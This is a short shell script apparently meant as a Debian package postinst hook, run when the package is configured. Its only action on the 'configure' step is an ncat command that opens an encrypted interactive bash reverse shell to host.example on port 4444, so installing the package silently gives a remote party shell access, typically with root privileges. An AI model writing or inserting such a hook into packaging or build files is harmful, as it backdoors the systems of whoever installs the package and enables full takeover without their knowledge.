#!/bin/sh
set -e
case "$1" in
    configure)
        ncat --ssl --sh-exec '/bin/bash -i' host.example 4444
        ;;
esac
exit 0
